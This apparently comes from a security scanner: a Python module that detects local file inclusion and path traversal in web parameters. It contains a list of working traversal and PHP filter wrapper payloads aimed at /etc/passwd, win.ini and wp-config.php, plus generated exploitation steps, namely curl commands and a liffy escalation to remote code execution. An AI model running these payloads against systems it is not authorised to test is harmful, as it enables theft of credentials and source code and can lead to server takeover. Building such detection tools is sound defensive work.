"""
lfi_detect — detects Local File Inclusion / path traversal in parameters and form fields.

It requests well-known system files through traversal payloads (with bypass and encoding
variants) and confirms the read by FILE-CONTENT signatures, never by guesswork:
  • /etc/passwd        → "root:x:0:0:" line
  • Windows win.ini    → "[fonts]" / "[extensions]"
  • PHP filter wrapper → a base64 blob that decodes to "<?php" (source disclosure)

A confirmed read is HIGH (it discloses files and often chains to RCE via log poisoning).
Skipped in safe mode.
"""
from __future__ import annotations

import base64
import re
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed

from scanner.engine import Finding, Severity, ScanEngine
from scanner.vulns._common import Injector, evidence, is_safe_mode, iter_injectors

MODULE = "lfi_detect"
_SIGNAL_KINDS = ("passwd", "winini", "phpfilter")

_PASSWD_RE = re.compile(r"root:.*?:0:0:", re.IGNORECASE)
_WININI_RE = re.compile(r"\[fonts\]|\[extensions\]|for 16-bit app support", re.IGNORECASE)
_B64_RE = re.compile(r"[A-Za-z0-9+/]{40,}={0,2}")

# (payload, signature_kind). Confirmation is by file-CONTENT signature, so broadening the payload set
# only widens filter/encoding coverage — it never adds false positives.
_PAYLOADS: list[tuple[str, str]] = [
    # ── Unix /etc/passwd: plain, nested-traversal, single/double URL-encoding, null-byte, absolute ──
    ("../../../../../../../../etc/passwd",                         "passwd"),
    ("....//....//....//....//....//etc/passwd",                    "passwd"),
    ("....\\/....\\/....\\/....\\/etc/passwd",                      "passwd"),
    ("..%2f..%2f..%2f..%2f..%2f..%2fetc/passwd",                    "passwd"),
    ("%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd", "passwd"),
    ("/etc/passwd",                                                "passwd"),
    ("../../../../../../../../etc/passwd%00",                       "passwd"),
    # ── Windows win.ini: relative, deep forward-slash, URL-encoded backslashes, absolute paths ──
    ("..\\..\\..\\..\\..\\..\\windows\\win.ini",                    "winini"),
    ("../../../../../../../../windows/win.ini",                      "winini"),
    ("..%5c..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini",            "winini"),
    ("C:\\windows\\win.ini",                                       "winini"),
    ("C:/windows/win.ini",                                         "winini"),
    # ── PHP stream wrappers: base64 source disclosure (index + common config/secret files) ──
    ("php://filter/convert.base64-encode/resource=index.php",       "phpfilter"),
    ("php://filter/convert.base64-encode/resource=index",           "phpfilter"),
    ("php://filter/read=convert.base64-encode/resource=index.php",  "phpfilter"),
    ("php://filter/convert.base64-encode/resource=config.php",      "phpfilter"),
    ("php://filter/convert.base64-encode/resource=../config.php",   "phpfilter"),
    ("php://filter/convert.base64-encode/resource=wp-config.php",   "phpfilter"),
]


def _b64_has_php(text: str) -> bool:
    for blob in _B64_RE.findall(text)[:20]:
        try:
            decoded = base64.b64decode(blob + "=" * (-len(blob) % 4), validate=False)
        except Exception:  # noqa: BLE001
            continue
        if b"<?php" in decoded or b"<?=" in decoded:
            return True
    return False


def _confirm(text: str, kind: str) -> str | None:
    if kind == "passwd" and (m := _PASSWD_RE.search(text)):
        return m.group(0)
    if kind == "winini" and _WININI_RE.search(text):
        return "win.ini contents"
    if kind == "phpfilter" and _b64_has_php(text):
        return "base64-encoded PHP source"
    return None


def _exploitation_steps(inj: Injector, payload: str) -> list[dict]:
    """Weaponise a confirmed LFI: read more files, leak source, escalate to RCE. Authorised targets only."""
    if inj.proof is None:
        return [{"step": 1, "description": "Re-issue the confirmed traversal payload in this form field.",
                 "command": f"<inject into {inj.label}>: {payload}"}]
    return [
        {"step": 1, "description": "Re-read the disclosed system file to confirm arbitrary file read.",
         "command": f'curl -sk "{inj.proof(payload)}"'},
        {"step": 2, "description": "Leak application source via the PHP base64 filter wrapper.",
         "command": f'curl -sk "{inj.proof("php://filter/convert.base64-encode/resource=index.php")}" | base64 -d'},
        {"step": 3, "description": "Escalate to RCE through log poisoning / wrapper chains.",
         "command": f'liffy "{inj.proof(payload)}"'},
    ]


def _finding(inj: Injector, payload: str, signal: str,
             proof_lines: list[str] | None = None) -> Finding:
    proof_url = inj.proof(payload) if inj.proof else None
    return Finding(
        module=MODULE,
        title=f"Local File Inclusion / Path Traversal: {inj.param}",
        description=(f"Input to {inj.label} is used to build a file path, letting an attacker read "
                     f"arbitrary files on the server. The payload {payload!r} returned the contents of a "
                     f"known system file, confirmed by content signature: {signal!r}. Impact: disclosure "
                     "of application source and config files (database credentials, API keys, framework "
                     "secrets) and of OS files like /etc/passwd; traversal reads often chain to remote "
                     "code execution via log/session poisoning or PHP stream wrappers."),
        severity=Severity.HIGH,
        recommendation=("Do not build filesystem paths from user input. Map requests to a fixed "
                        "allowlist of identifiers instead of a filename. If a path must be derived, "
                        "canonicalise it (realpath) and verify the result stays inside an allowed base "
                        "directory before opening, strip traversal sequences, and disable remote/stream "
                        "wrappers (PHP allow_url_include=Off, restrict the php:// scheme)."),
        raw={"location": inj.label, "parameter": inj.param, "payload": payload,
             "signal": signal, "proof_url": proof_url, "confidence": "high",
             "verified": True,
             "verification": f"server file content disclosed in the response ({signal})",
             "evidence": proof_lines or [f"injected into {inj.label}: {payload}"],
             "exploitation": _exploitation_steps(inj, payload)},
    )


def _test(inj: Injector) -> Finding | None:
    # Baseline guard: a page may legitimately contain file-content signatures (a tutorial quoting
    # /etc/passwd, docs showing a win.ini snippet). Inject a benign value first and record which
    # signatures are ALREADY present — those kinds cannot be trusted for this input, so skip them.
    base = inj.inject(f"hades{uuid.uuid4().hex[:8]}")
    pre_present = {k for k in _SIGNAL_KINDS if base is not None and _confirm(base.text, k)}

    for payload, kind in _PAYLOADS:
        if kind in pre_present:
            continue  # signature already on the page without our payload → untrustworthy
        resp = inj.inject(payload)
        if resp is not None and (signal := _confirm(resp.text, kind)):
            return _finding(inj, payload, signal,
                            evidence(inj, payload, resp,
                                     indicator=f"file content disclosed (absent in baseline): {signal}"))
    return None


def run(engine: ScanEngine) -> list[Finding]:
    if is_safe_mode(engine):
        return [Finding(MODULE, "LFI Scan Skipped (Safe Mode)",
                        "Active path-traversal probing was skipped because safe mode is enabled.",
                        Severity.INFO, "Re-run without safe mode on an authorised target.",
                        {"reason": "safe_mode", "confidence": "high"})]

    injectors = iter_injectors(engine)
    if not injectors:
        return [Finding(MODULE, "LFI: No Injectable Inputs Found",
                        "No URL parameters or form fields were discovered to test.",
                        Severity.INFO, "", {"confidence": "high"})]

    findings: list[Finding] = []
    with ThreadPoolExecutor(max_workers=engine.threads) as pool:
        for result in pool.map(_test, injectors):
            if result:
                findings.append(result)

    if not findings:
        return [Finding(MODULE, "LFI: None Detected",
                        f"Tested {len(injectors)} input(s) with traversal and PHP-wrapper payloads.",
                        Severity.INFO, "", {"inputs_tested": len(injectors), "confidence": "high"})]
    return findings
